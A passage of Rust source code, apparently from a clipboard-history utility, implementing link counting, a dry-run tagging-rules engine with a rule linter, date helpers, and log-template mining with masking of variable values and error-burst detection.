        if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
            continue;
        }
        let Ok(report) = extract_links_text(&entry.text) else {
            continue;
        };
        if report.total_found > 0 {
            entries_with_links = entries_with_links.saturating_add(1);
        }
        total_found = total_found.saturating_add(report.total_found);
        for link in report.links {
            match all.get_mut(&link.canonical) {
                Some(existing) => {
                    existing.occurrences = existing.occurrences.saturating_add(link.occurrences);
                }
                None => {
                    all.insert(link.canonical.clone(), link);
                }
            }
        }
    }
    let links: Vec<ExtractedLink> = all.into_values().collect();
    let flagged_links = links.iter().filter(|l| !l.flags.is_empty()).count();
    let unique = links.len();
    LinkCensus {
        scanned_entries: entries.len(),
        entries_with_links,
        total_found,
        unique,
        domains: domain_census(&links),
        flagged_links,
        truncated: unique > MAX_LEAP16_LISTED,
    }
}

// =====================================================================
// 3. Tagging-rules engine (dry-run preview only)
// =====================================================================

/// One condition on an entry. A rule's matchers are ANDed;
/// a rule with no matchers matches every (non-sensitive)
/// entry, which the linter flags.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum TagMatcher {
    Kind(EntryKind),
    /// Case-insensitive substring.
    Contains(String),
    /// Case-insensitive prefix of the trimmed text.
    Prefix(String),
    /// Case-insensitive suffix of the trimmed text.
    Suffix(String),
    /// Glob over the whole text (`*` any run, `?` one char),
    /// case-insensitive, bounded iterative matching.
    Glob(String),
    /// Entry contains a link whose host equals this domain
    /// or is a subdomain of it.
    Domain(String),
    MinBytes(usize),
    MaxBytes(usize),
    MinLines(usize),
    Pinned(bool),
    SourceIs(Source),
    /// Entry age at preview time at least this many seconds.
    OlderThanSecs(i64),
    /// Entry age at preview time at most this many seconds.
    NewerThanSecs(i64),
    MinCopies(u32),
}

impl TagMatcher {
    pub fn label(&self) -> &'static str {
        match self {
            TagMatcher::Kind(_) => "kind",
            TagMatcher::Contains(_) => "contains",
            TagMatcher::Prefix(_) => "prefix",
            TagMatcher::Suffix(_) => "suffix",
            TagMatcher::Glob(_) => "glob",
            TagMatcher::Domain(_) => "domain",
            TagMatcher::MinBytes(_) => "min-bytes",
            TagMatcher::MaxBytes(_) => "max-bytes",
            TagMatcher::MinLines(_) => "min-lines",
            TagMatcher::Pinned(_) => "pinned",
            TagMatcher::SourceIs(_) => "source",
            TagMatcher::OlderThanSecs(_) => "older-than",
            TagMatcher::NewerThanSecs(_) => "newer-than",
            TagMatcher::MinCopies(_) => "min-copies",
        }
    }
    fn pattern_text(&self) -> Option<&str> {
        match self {
            TagMatcher::Contains(s)
            | TagMatcher::Prefix(s)
            | TagMatcher::Suffix(s)
            | TagMatcher::Glob(s)
            | TagMatcher::Domain(s) => Some(s),
            _ => None,
        }
    }
}

/// One tagging rule: when every matcher holds, propose
/// adding `tags`. Rules run highest `priority` first
/// (ties: declaration order); a matching `stop` rule ends
/// evaluation for that entry.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct TagRule {
    pub name: String,
    pub matchers: Vec<TagMatcher>,
    pub tags: Vec<String>,
    pub priority: i32,
    pub stop: bool,
    pub enabled: bool,
}

impl TagRule {
    pub fn new(name: &str, matchers: Vec<TagMatcher>, tags: Vec<String>) -> Self {
        TagRule {
            name: name.to_string(),
            matchers,
            tags,
            priority: 0,
            stop: false,
            enabled: true,
        }
    }
}

/// A problem found by [`lint_tag_rules`].
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct TagRuleIssue {
    pub rule: String,
    pub kind: TagRuleIssueKind,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum TagRuleIssueKind {
    EmptyName,
    DuplicateName,
    /// No matchers: matches everything.
    MatchAll,
    NoTags,
    InvalidTag,
    DuplicateTag,
    TooManyMatchers,
    TooManyTags,
    EmptyPattern,
    PatternTooLong,
    /// Pattern looks sensitive: refused, so a rule cannot
    /// be used to probe whether a secret is in history.
    SensitivePattern,
    /// An earlier (higher-priority) stop rule matches
    /// everything, so this rule can never fire.
    Unreachable,
    /// Identical matchers and tags to an earlier rule.
    ShadowedDuplicate,
    /// Min bound above the matching max bound.
    ContradictoryBounds,
    Disabled,
}

impl TagRuleIssueKind {
    pub fn label(self) -> &'static str {
        match self {
            TagRuleIssueKind::EmptyName => "empty-name",
            TagRuleIssueKind::DuplicateName => "duplicate-name",
            TagRuleIssueKind::MatchAll => "match-all",
            TagRuleIssueKind::NoTags => "no-tags",
            TagRuleIssueKind::InvalidTag => "invalid-tag",
            TagRuleIssueKind::DuplicateTag => "duplicate-tag",
            TagRuleIssueKind::TooManyMatchers => "too-many-matchers",
            TagRuleIssueKind::TooManyTags => "too-many-tags",
            TagRuleIssueKind::EmptyPattern => "empty-pattern",
            TagRuleIssueKind::PatternTooLong => "pattern-too-long",
            TagRuleIssueKind::SensitivePattern => "sensitive-pattern",
            TagRuleIssueKind::Unreachable => "unreachable",
            TagRuleIssueKind::ShadowedDuplicate => "shadowed-duplicate",
            TagRuleIssueKind::ContradictoryBounds => "contradictory-bounds",
            TagRuleIssueKind::Disabled => "disabled",
        }
    }
    /// Issues that make a preview refuse to run at all.
    fn is_fatal(self) -> bool {
        matches!(
            self,
            TagRuleIssueKind::SensitivePattern
                | TagRuleIssueKind::TooManyMatchers
                | TagRuleIssueKind::TooManyTags
                | TagRuleIssueKind::PatternTooLong
        )
    }
}

/// Rules in evaluation order: enabled first by priority
/// descending, declaration order breaking ties. Returns
/// indices into `rules`.
fn rule_order(rules: &[TagRule]) -> Vec<usize> {
    let mut order: Vec<usize> = (0..rules.len()).collect();
    order.sort_by(|&a, &b| {
        rules[b]
            .enabled
            .cmp(&rules[a].enabled)
            .then_with(|| rules[b].priority.cmp(&rules[a].priority))
            .then_with(|| a.cmp(&b))
    });
    order
}

/// Lint a rule set without touching any history.
pub fn lint_tag_rules(rules: &[TagRule]) -> Vec<TagRuleIssue> {
    let mut issues: Vec<TagRuleIssue> = Vec::new();
    if rules.len() > MAX_TAG_RULES {
        // Reported against a synthetic name; preview refuses.
        issues.push(TagRuleIssue {
            rule: "<rule-set>".into(),
            kind: TagRuleIssueKind::TooManyMatchers,
        });
    }
    let mut push = |rule: &TagRule, kind: TagRuleIssueKind| {
        if issues.len() < MAX_LEAP16_LISTED {
            issues.push(TagRuleIssue {
                rule: truncate_chars(&rule.name, 64),
                kind,
            });
        }
    };
    let mut names: HashSet<String> = HashSet::new();
    for rule in rules.iter().take(MAX_TAG_RULES) {
        if rule.name.trim().is_empty() {
            push(rule, TagRuleIssueKind::EmptyName);
        } else if !names.insert(rule.name.clone()) {
            push(rule, TagRuleIssueKind::DuplicateName);
        }
        if !rule.enabled {
            push(rule, TagRuleIssueKind::Disabled);
        }
        if rule.matchers.is_empty() {
            push(rule, TagRuleIssueKind::MatchAll);
        }
        if rule.matchers.len() > MAX_RULE_MATCHERS {
            push(rule, TagRuleIssueKind::TooManyMatchers);
        }
        if rule.tags.is_empty() {
            push(rule, TagRuleIssueKind::NoTags);
        }
        if rule.tags.len() > MAX_RULE_TAGS {
            push(rule, TagRuleIssueKind::TooManyTags);
        }
        let mut seen_tags: HashSet<String> = HashSet::new();
        for tag in &rule.tags {
            match normalize_tag(tag) {
                Ok(normalised) => {
                    if !seen_tags.insert(normalised) {
                        push(rule, TagRuleIssueKind::DuplicateTag);
                    }
                }
                Err(_) => push(rule, TagRuleIssueKind::InvalidTag),
            }
        }
        let mut min_bytes: Option<usize> = None;
        let mut max_bytes: Option<usize> = None;
        let mut older: Option<i64> = None;
        let mut newer: Option<i64> = None;
        for matcher in &rule.matchers {
            if let Some(pattern) = matcher.pattern_text() {
                if pattern.trim().is_empty() {
                    push(rule, TagRuleIssueKind::EmptyPattern);
                }
                if pattern.len() > 512 {
                    push(rule, TagRuleIssueKind::PatternTooLong);
                }
                if looks_sensitive(pattern) {
                    push(rule, TagRuleIssueKind::SensitivePattern);
                }
            }
            match matcher {
                TagMatcher::MinBytes(n) => min_bytes = Some(*n),
                TagMatcher::MaxBytes(n) => max_bytes = Some(*n),
                TagMatcher::OlderThanSecs(n) => older = Some(*n),
                TagMatcher::NewerThanSecs(n) => newer = Some(*n),
                _ => {}
            }
        }
        if let (Some(min), Some(max)) = (min_bytes, max_bytes) {
            if min > max {
                push(rule, TagRuleIssueKind::ContradictoryBounds);
            }
        }
        if let (Some(o), Some(n)) = (older, newer) {
            if o > n {
                push(rule, TagRuleIssueKind::ContradictoryBounds);
            }
        }
    }
    // Reachability / shadowing in evaluation order.
    let order = rule_order(rules);
    let mut blocked_by_stop_all = false;
    let mut seen_shapes: Vec<String> = Vec::new();
    for &idx in &order {
        let rule = &rules[idx];
        if !rule.enabled {
            continue;
        }
        if blocked_by_stop_all {
            push(rule, TagRuleIssueKind::Unreachable);
        }
        let shape = format!("{:?}|{:?}", rule.matchers, rule.tags);
        if seen_shapes.contains(&shape) {
            push(rule, TagRuleIssueKind::ShadowedDuplicate);
        } else {
            seen_shapes.push(shape);
        }
        if rule.stop && rule.matchers.is_empty() {
            blocked_by_stop_all = true;
        }
    }
    issues
}

/// Bounded iterative glob match (`*`, `?`), case-insensitive
/// via pre-lowered inputs. Classic two-pointer algorithm
/// with single-star backtracking: linear-ish, never
/// exponential on hostile patterns like `*a*a*a*b`.
fn glob_match(pattern: &[char], text: &[char]) -> bool {
    let (mut p, mut t) = (0usize, 0usize);
    let (mut star_p, mut star_t): (Option<usize>, usize) = (None, 0);
    while t < text.len() {
        if p < pattern.len() && (pattern[p] == '?' || pattern[p] == text[t]) {
            p += 1;
            t += 1;
        } else if p < pattern.len() && pattern[p] == '*' {
            star_p = Some(p);
            star_t = t;
            p += 1;
        } else if let Some(sp) = star_p {
            p = sp + 1;
            star_t += 1;
            t = star_t;
        } else {
            return false;
        }
    }
    while p < pattern.len() && pattern[p] == '*' {
        p += 1;
    }
    p == pattern.len()
}

fn matcher_matches(matcher: &TagMatcher, entry: &Entry, lower_text: &str, now: i64) -> bool {
    match matcher {
        TagMatcher::Kind(kind) => entry.kind == *kind,
        TagMatcher::Contains(p) => !p.is_empty() && lower_text.contains(&lower_capped(p, 512)),
        TagMatcher::Prefix(p) => {
            !p.is_empty() && lower_text.trim_start().starts_with(&lower_capped(p, 512))
        }
        TagMatcher::Suffix(p) => {
            !p.is_empty() && lower_text.trim_end().ends_with(&lower_capped(p, 512))
        }
        TagMatcher::Glob(p) => {
            let pattern: Vec<char> = lower_capped(p, 512).chars().take(512).collect();
            let text: Vec<char> = lower_text.chars().take(8192).collect();
            glob_match(&pattern, &text)
        }
        TagMatcher::Domain(domain) => {
            let domain = lower_capped(domain.trim().trim_start_matches('.'), 253);
            if domain.is_empty() {
                return false;
            }
            match extract_links_text(&entry.text) {
                Ok(report) => report.links.iter().any(|link| {
                    link.host == domain
                        || link
                            .host
                            .strip_suffix(&domain)
                            .map(|head| head.ends_with('.'))
                            .unwrap_or(false)
                }),
                Err(_) => false,
            }
        }
        TagMatcher::MinBytes(n) => entry.text.len() >= *n,
        TagMatcher::MaxBytes(n) => entry.text.len() <= *n,
        TagMatcher::MinLines(n) => entry.text.lines().take(n.saturating_add(1)).count() >= *n,
        TagMatcher::Pinned(pinned) => entry.pinned == *pinned,
        TagMatcher::SourceIs(source) => entry.source == *source,
        TagMatcher::OlderThanSecs(secs) => now.saturating_sub(entry.created_unix) >= *secs,
        TagMatcher::NewerThanSecs(secs) => {
            let age = now.saturating_sub(entry.created_unix);
            age >= 0 && age <= *secs
        }
        TagMatcher::MinCopies(n) => entry.copy_count >= *n,
    }
}

/// Tags one rule set proposes for one entry, plus the names
/// of rules that fired. Sensitive entries are refused.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct EntryTagProposal {
    pub id: u64,
    pub add_tags: Vec<String>,
    pub matched_rules: Vec<String>,
}

fn propose_for_entry(
    entry: &Entry,
    rules: &[TagRule],
    order: &[usize],
    now: i64,
) -> EntryTagProposal {
    let lower_text = lower_capped(&entry.text, MAX_LEAP16_SCAN_BYTES);
    let mut tags: Vec<String> = Vec::new();
    let mut matched: Vec<String> = Vec::new();
    for &idx in order {
        let rule = &rules[idx];
        if !rule.enabled {
            continue;
        }
        if rule
            .matchers
            .iter()
            .all(|m| matcher_matches(m, entry, &lower_text, now))
        {
            matched.push(truncate_chars(&rule.name, 64));
            for tag in &rule.tags {
                if let Ok(normalised) = normalize_tag(tag) {
                    if !tags.contains(&normalised) && tags.len() < MAX_RULE_TAGS * 4 {
                        tags.push(normalised);
                    }
                }
            }
            if rule.stop {
                break;
            }
        }
    }
    tags.sort();
    EntryTagProposal {
        id: entry.id,
        add_tags: tags,
        matched_rules: matched,
    }
}

fn check_rules(rules: &[TagRule]) -> Result<(), String> {
    if rules.len() > MAX_TAG_RULES {
        return Err(format!("at most {MAX_TAG_RULES} tagging rules"));
    }
    if lint_tag_rules(rules)
        .iter()
        .any(|issue| issue.kind.is_fatal())
    {
        return Err("tagging rules refused: sensitive or oversize pattern".into());
    }
    Ok(())
}

/// Propose tags for one entry. Dry run: nothing is stored.
pub fn tag_proposal_for_entry(
    entry: &Entry,
    rules: &[TagRule],
    now: i64,
) -> Result<EntryTagProposal, String> {
    check_entry(entry)?;
    check_rules(rules)?;
    Ok(propose_for_entry(entry, rules, &rule_order(rules), now))
}

/// Per-rule hit count in a preview.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct TagRuleHit {
    pub rule: String,
    pub hits: usize,
}

/// Dry-run preview of a rule set over non-sensitive
/// history. Sensitive entries are excluded before matching
/// and never counted; nothing is mutated.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct TagPreview {
    pub scanned: usize,
    /// Entries that would gain at least one tag.
    pub changed: usize,
    pub assignments: Vec<EntryTagProposal>,
    pub rule_hits: Vec<TagRuleHit>,
    pub issues: Vec<TagRuleIssue>,
    pub truncated: bool,
}

pub fn preview_tag_rules(
    history: &History,
    rules: &[TagRule],
    now: i64,
) -> Result<TagPreview, String> {
    check_rules(rules)?;
    let issues = lint_tag_rules(rules);
    let order = rule_order(rules);
    let entries = visible_entries(history);
    let mut assignments: Vec<EntryTagProposal> = Vec::new();
    let mut hit_counts: HashMap<String, usize> = HashMap::new();
    let mut changed = 0usize;
    for entry in &entries {
        if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
            continue;
        }
        let proposal = propose_for_entry(entry, rules, &order, now);
        for name in &proposal.matched_rules {
            *hit_counts.entry(name.clone()).or_insert(0) += 1;
        }
        if !proposal.add_tags.is_empty() {
            changed = changed.saturating_add(1);
            if assignments.len() < MAX_LEAP16_LISTED {
                assignments.push(proposal);
            }
        }
    }
    let mut rule_hits: Vec<TagRuleHit> = rules
        .iter()
        .map(|rule| TagRuleHit {
            rule: truncate_chars(&rule.name, 64),
            hits: hit_counts
                .get(&truncate_chars(&rule.name, 64))
                .copied()
                .unwrap_or(0),
        })
        .collect();
    rule_hits.sort_by(|a, b| b.hits.cmp(&a.hits).then_with(|| a.rule.cmp(&b.rule)));
    Ok(TagPreview {
        scanned: entries.len(),
        changed,
        truncated: changed > assignments.len(),
        assignments,
        rule_hits,
        issues,
    })
}

// =====================================================================
// Calendar helpers (shared by log mining and date mentions)
// =====================================================================

fn is_leap_year(year: i64) -> bool {
    (year % 4 == 0 && year % 100 != 0) || year % 400 == 0
}

fn days_in_month(year: i64, month: u32) -> Option<u32> {
    match month {
        1 | 3 | 5 | 7 | 8 | 10 | 12 => Some(31),
        4 | 6 | 9 | 11 => Some(30),
        2 => Some(if is_leap_year(year) { 29 } else { 28 }),
        _ => None,
    }
}

/// Days since 1970-01-01 for a validated civil date
/// (Howard Hinnant's algorithm, checked arithmetic).
fn days_from_civil(year: i64, month: u32, day: u32) -> Option<i64> {
    if !(1970..=9999).contains(&year) {
        return None;
    }
    let dim = days_in_month(year, month)?;
    if day == 0 || day > dim {
        return None;
    }
    let y = if month <= 2 { year - 1 } else { year };
    let era = y.div_euclid(400);
    let yoe = y.rem_euclid(400);
    let mp = if month > 2 {
        i64::from(month) - 3
    } else {
        i64::from(month) + 9
    };
    let doy = (153 * mp + 2) / 5 + i64::from(day) - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era.checked_mul(146_097)?
        .checked_add(doe)?
        .checked_sub(719_468)
}

/// Epoch seconds for a validated UTC date-time.
fn epoch_from_civil(
    year: i64,
    month: u32,
    day: u32,
    hour: u32,
    minute: u32,
    second: u32,
) -> Option<i64> {
    if hour > 23 || minute > 59 || second > 60 {
        return None;
    }
    let days = days_from_civil(year, month, day)?;
    days.checked_mul(86_400)?
        .checked_add(i64::from(hour) * 3_600 + i64::from(minute) * 60 + i64::from(second))
}

/// Weekday of an epoch day: 0 = Monday .. 6 = Sunday.
/// 1970-01-01 was a Thursday.
fn weekday_of_epoch_day(days: i64) -> usize {
    (days.rem_euclid(7) + 3).rem_euclid(7) as usize
}

const WEEKDAY_NAMES: [&str; 7] = [
    "monday",
    "tuesday",
    "wednesday",
    "thursday",
    "friday",
    "saturday",
    "sunday",
];

fn month_from_name(name: &str) -> Option<u32> {
    match name {
        "jan" | "january" => Some(1),
        "feb" | "february" => Some(2),
        "mar" | "march" => Some(3),
        "apr" | "april" => Some(4),
        "may" => Some(5),
        "jun" | "june" => Some(6),
        "jul" | "july" => Some(7),
        "aug" | "august" => Some(8),
        "sep" | "sept" | "september" => Some(9),
        "oct" | "october" => Some(10),
        "nov" | "november" => Some(11),
        "dec" | "december" => Some(12),
        _ => None,
    }
}

// =====================================================================
// 4. Log-template mining + error bursts
// =====================================================================

/// Severity level recognised at the start of a log line.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum LogLevel {
    Unknown,
    Trace,
    Debug,
    Info,
    Warn,
    Error,
    Fatal,
}

impl LogLevel {
    pub fn label(self) -> &'static str {
        match self {
            LogLevel::Unknown => "unknown",
            LogLevel::Trace => "trace",
            LogLevel::Debug => "debug",
            LogLevel::Info => "info",
            LogLevel::Warn => "warn",
            LogLevel::Error => "error",
            LogLevel::Fatal => "fatal",
        }
    }
    fn index(self) -> usize {
        match self {
            LogLevel::Unknown => 0,
            LogLevel::Trace => 1,
            LogLevel::Debug => 2,
            LogLevel::Info => 3,
            LogLevel::Warn => 4,
            LogLevel::Error => 5,
            LogLevel::Fatal => 6,
        }
    }
    fn is_error(self) -> bool {
        matches!(self, LogLevel::Error | LogLevel::Fatal)
    }
}

/// One mined log template: the line shape with variable
/// parts (numbers, ids, addresses, quoted strings) masked.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct LogTemplate {
    pub template: String,
    pub count: usize,
    pub max_level: LogLevel,
    pub first_line: usize,
    pub last_line: usize,
}

/// A run of lines with a dense cluster of errors.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct LogBurst {
    pub start_line: usize,
    pub end_line: usize,
    pub errors: usize,
}

/// Log-mining report for one text / entry.
#[derive(Clone, Debug, PartialEq)]
pub struct LogReport {
    pub lines: usize,
    /// Lines with a recognised level or timestamp.
    pub parsed_lines: usize,
    /// Counts indexed by level order: unknown, trace, debug,
    /// info, warn, error, fatal.
    pub level_counts: [usize; 7],
    pub error_rate: f64,
    pub templates: Vec<LogTemplate>,
    pub distinct_templates: usize,
    pub bursts: Vec<LogBurst>,
    /// Earliest / latest parsed timestamps (epoch seconds).
    pub first_timestamp: Option<i64>,
    pub last_timestamp: Option<i64>,
    pub span_secs: Option<i64>,
    pub truncated: bool,
}

fn parse_level_token(token: &str) -> Option<LogLevel> {
    let t = token
        .trim_matches(|c| matches!(c, '[' | ']' | '(' | ')' | ':' | '-' | '|'))
        .to_ascii_lowercase();
    match t.as_str() {
        "trace" | "trc" => Some(LogLevel::Trace),
        "debug" | "dbg" => Some(LogLevel::Debug),
        "info" | "inf" | "notice" => Some(LogLevel::Info),
        "warn" | "warning" | "wrn" => Some(LogLevel::Warn),
        "error" | "err" => Some(LogLevel::Error),
        "fatal" | "critical" | "crit" | "panic" | "alert" | "emerg" => Some(LogLevel::Fatal),
        _ => None,
    }
}

/// Parse an ISO-ish `YYYY-MM-DD[ T]HH:MM[:SS]` prefix.
/// Returns (epoch, chars consumed).
fn parse_iso_prefix(line: &str) -> Option<(i64, usize)> {
    let chars: Vec<char> = line.chars().take(32).collect();
    let digits = |from: usize, len: usize| -> Option<i64> {
        if from + len > chars.len() {
            return None;
        }
        let mut value: i64 = 0;
        for c in &chars[from..from + len] {
            value = value
                .checked_mul(10)?
                .checked_add(i64::from(c.to_digit(10)?))?;
        }
        Some(value)
    };
    if chars.len() < 10 || chars[4] != '-' || chars[7] != '-' {
        return None;
    }
    let year = digits(0, 4)?;
    let month = u32::try_from(digits(5, 2)?).ok()?;
    let day = u32::try_from(digits(8, 2)?).ok()?;
    let mut consumed = 10usize;
    let (mut hour, mut minute, mut second) = (0u32, 0u32, 0u32);
    if chars.len() >= 16 && (chars[10] == 'T' || chars[10] == ' ') && chars[13] == ':' {
        hour = u32::try_from(digits(11, 2)?).ok()?;
        minute = u32::try_from(digits(14, 2)?).ok()?;
        consumed = 16;
        if chars.len() >= 19 && chars[16] == ':' {
            if let Some(sec) = digits(17, 2) {
                second = u32::try_from(sec).ok()?;
                consumed = 19;
            }
        }
        // Fractional seconds / zone suffixes are skipped by
        // the caller's token scan; epoch is naive-UTC.
    }
    Some((
        epoch_from_civil(year, month, day, hour, minute, second)?,
        consumed,
    ))
}

fn is_uuid_shape(token: &str) -> bool {
    let parts: Vec<&str> = token.split('-').collect();
    parts.len() == 5
        && [8usize, 4, 4, 4, 12]
            .iter()
            .zip(&parts)
            .all(|(len, part)| part.len() == *len && part.chars().all(|c| c.is_ascii_hexdigit()))
}

fn is_ipv4_shape(token: &str) -> bool {
    host_is_ip(token.trim_matches(|c| matches!(c, '[' | ']' | '(' | ')' | ',' | ':')))
}

/// Mask one whitespace-delimited token for templating.
fn mask_log_token(token: &str) -> String {
    let core = token.trim_matches(|c| matches!(c, ',' | ';' | '(' | ')' | '[' | ']'));
    if core.is_empty() {
        return token.to_string();
    }
    if is_uuid_shape(core) {
        return "<uuid>".into();
    }
    if is_ipv4_shape(core) {
        return "<ip>".into();
    }
    // Email-shaped tokens are raw values, digit or not.
    if core.contains('@') {
        return "<email>".into();
    }
    // key=value: keep the key, mask the value whatever it
    // looks like (alpha-only session/user values are raw
    // variable values too).
    if let Some((key, value)) = core.split_once('=') {
        if !key.is_empty()
            && !value.is_empty()
            && key
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
        {
            return format!("{key}=<val>");
        }
    }
    let has_digit = core.chars().any(|c| c.is_ascii_digit());
    if !has_digit {
        return truncate_chars(token, 48);
    }
    let all_numeric = core
        .chars()
        .all(|c| c.is_ascii_digit() || matches!(c, '.' | ',' | '-' | '+' | '%' | 'x' | 'X'));
    if all_numeric {
        return "<num>".into();
    }
    let hexish = core.len() >= 8
        && core
            .trim_start_matches("0x")
            .chars()
            .all(|c| c.is_ascii_hexdigit());
    if hexish {
        return "<hex>".into();
    }
    if core.contains('/') || core.contains('\\') {
        return "<path>".into();
    }
    // Mixed alphanumeric id (abc123def): mask digit runs.
    let mut out = String::new();
    let mut in_digits = false;
    for c in core.chars() {
        if c.is_ascii_digit() {
            if !in_digits {
                out.push('#');
                in_digits = true;
            }
        } else {
            out.push(c);
            in_digits = false;
        }
    }
    truncate_chars(&out, 48)
}

/// Turn one log line into (level, timestamp, template).
fn analyse_log_line(line: &str) -> (LogLevel, Option<i64>, String) {
    let trimmed = line.trim();
    #[allow(unused_assignments)]
    let mut rest_owned = String::new();
    let mut rest = trimmed;
    let mut timestamp = None;
    if let Some((epoch, consumed)) = parse_iso_prefix(trimmed) {
        timestamp = Some(epoch);
        rest_owned = trimmed.chars().skip(consumed).collect();
        rest = &rest_owned;
    }
    let mut level = LogLevel::Unknown;
    let mut tokens: Vec<&str> = rest.split_whitespace().take(64).collect();
    // Syslog-ish: "Jan 12 10:00:00 host prog[pid]: message"
    // and bracketed levels "[ERROR]" are handled by scanning
    // the first few tokens for a level word.
    let mut level_at: Option<usize> = None;
    for (i, token) in tokens.iter().take(4).enumerate() {
        if let Some(found) = parse_level_token(token) {
            level = found;
            level_at = Some(i);
            break;
        }
    }
    if let Some(i) = level_at {
        tokens.drain(..=i);
    }
    // Mask quoted spans first (they often carry ids/names).
    let joined = tokens.join(" ");
    let mut unquoted = String::with_capacity(joined.len());
    let mut chars = joined.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '"' || c == '\'' {
            let quote = c;
            let mut closed = false;
            for inner in chars.by_ref() {
                if inner == quote {
                    closed = true;
                    break;
                }
            }
            unquoted.push_str(if closed { "<str>" } else { "<str" });
        } else {
            unquoted.push(c);
        }
    }
    let template = unquoted
        .split_whitespace()
        .take(32)
        .map(mask_log_token)
        .collect::<Vec<_>>()
        .join(" ");
    (level, timestamp, truncate_chars(&template, 160))
}

/// Mine log templates / levels / error bursts from text.
/// Sensitive-looking input is refused; templates carry
/// masked shapes, never raw variable values.
pub fn log_report_text(text: &str) -> Result<LogReport, String> {
    check_text(text)?;
    let mut level_counts = [0usize; 7];
    let mut templates: HashMap<String, LogTemplate> = HashMap::new();
    let mut lines = 0usize;
    let mut parsed_lines = 0usize;
    let mut error_lines: Vec<usize> = Vec::new();
    let mut first_timestamp: Option<i64> = None;
    let mut last_timestamp: Option<i64> = None;
    let mut truncated = false;
    for (idx, line) in text.lines().enumerate() {
        if idx >= MAX_LOG_LINES {
            truncated = true;
            break;
        }
        if line.trim().is_empty() {
            continue;
        }
        lines = lines.saturating_add(1);
        let (level, timestamp, template) = analyse_log_line(line);
        level_counts[level.index()] = level_counts[level.index()].saturating_add(1);
        if level != LogLevel::Unknown || timestamp.is_some() {
            parsed_lines = parsed_lines.saturating_add(1);
        }
        if level.is_error() {
            error_lines.push(idx);
        }
        if let Some(epoch) = timestamp {
            first_timestamp = Some(first_timestamp.map_or(epoch, |f: i64| f.min(epoch)));
            last_timestamp = Some(last_timestamp.map_or(epoch, |l: i64| l.max(epoch)));
        }
        if template.is_empty() {
            continue;
        }
        match templates.get_mut(&template) {
            Some(existing) => {
                existing.count = existing.count.saturating_add(1);
                existing.last_line = idx;
                if level > existing.max_level {
                    existing.max_level = level;
                }
            }
            None => {
                if templates.len() < 1024 {
                    templates.insert(
                        template.clone(),
                        LogTemplate {
                            template,
                            count: 1,
                            max_level: level,
                            first_line: idx,
                            last_line: idx,
                        },
                    );
                } else {
                    truncated = true;
                }
            }
        }
    }
    // Error bursts: any 20-line window holding >= 5 errors,
    // merged into maximal spans.
    let mut bursts: Vec<LogBurst> = Vec::new();
    for (i, &start) in error_lines.iter().enumerate() {
        let in_window = error_lines[i..]
            .iter()
            .take_while(|&&line| line < start.saturating_add(20))
            .count();
        if in_window >= 5 {
            let end = error_lines[i + in_window - 1];
            match bursts.last_mut() {
                Some(last) if start <= last.end_line.saturating_add(20) => {
                    last.end_line = last.end_line.max(end);
                    last.errors = error_lines
                        .iter()
                        .filter(|&&line| line >= last.start_line && line <= last.end_line)
                        .count();
                }
                _ => bursts.push(LogBurst {
                    start_line: start,
                    end_line: end,
                    errors: in_window,
                }),
            }
        }
    }
    bursts.truncate(64);
    let errors =
        level_counts[LogLevel::Error.index()].saturating_add(level_counts[LogLevel::Fatal.index()]);
    let distinct_templates = templates.len();
    let mut template_list: Vec<LogTemplate> = templates.into_values().collect();
    template_list.sort_by(|a, b| {
        b.count
            .cmp(&a.count)
            .then_with(|| a.template.cmp(&b.template))
    });
    if template_list.len() > MAX_LEAP16_LISTED {
        truncated = true;
    }
    template_list.truncate(MAX_LEAP16_LISTED);
    Ok(LogReport {
        lines,
        parsed_lines,
        level_counts,
        error_rate: ratio(errors, lines),
        templates: template_list,
        distinct_templates,
        bursts,
        first_timestamp,
        last_timestamp,
        span_secs: match (first_timestamp, last_timestamp) {
            (Some(first), Some(last)) => Some(last.saturating_sub(first)),
            _ => None,
        },
        truncated,
    })
}

/// Log-mining report for one entry; sensitive refused.
pub fn log_report_entry(entry: &Entry) -> Result<LogReport, String> {
    check_entry(entry)?;
    log_report_text(&entry.text)
}

/// Aggregate log census over non-sensitive history.
#[derive(Clone, Debug, PartialEq)]
pub struct LogCensus {
    pub scanned_entries: usize,
    pub log_like_entries: usize,
    pub total_lines: usize,
    pub level_counts: [usize; 7],
    pub error_rate: f64,
    pub top_templates: Vec<LogTemplate>,
    pub entries_with_bursts: usize,
}

pub fn log_census_history(history: &History) -> LogCensus {
    let entries = visible_entries(history);
    let mut level_counts = [0usize; 7];
    let mut total_lines = 0usize;
    let mut log_like_entries = 0usize;
    let mut entries_with_bursts = 0usize;
    let mut merged: HashMap<String, LogTemplate> = HashMap::new();
    for entry in &entries {
        if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
            continue;
        }
        let Ok(report) = log_report_text(&entry.text) else {
            continue;
        };
        // "Log-like": at least 3 lines and half parsed.
        if report.lines < 3 || report.parsed_lines * 2 < report.lines {
            continue;
        }
        log_like_entries = log_like_entries.saturating_add(1);
        total_lines = total_lines.saturating_add(report.lines);
        for (i, count) in report.level_counts.iter().enumerate() {
            level_counts[i] = level_counts[i].saturating_add(*count);
        }
        if !report.bursts.is_empty() {
            entries_with_bursts = entries_with_bursts.saturating_add(1);
        }
        for template in report.templates {
            match merged.get_mut(&template.template) {
                Some(existing) => {
                    existing.count = existing.count.saturating_add(template.count);
                    if template.max_level > existing.max_level {
                        existing.max_level = template.max_level;
                    }
                }
                None => {
                    if merged.len() < 1024 {
                        merged.insert(template.template.clone(), template);
                    }
                }
            }
        }
    }
    let errors =
        level_counts[LogLevel::Error.index()].saturating_add(level_counts[LogLevel::Fatal.index()]);
    let mut top_templates: Vec<LogTemplate> = merged.into_values().collect();
    top_templates.sort_by(|a, b| {
        b.count
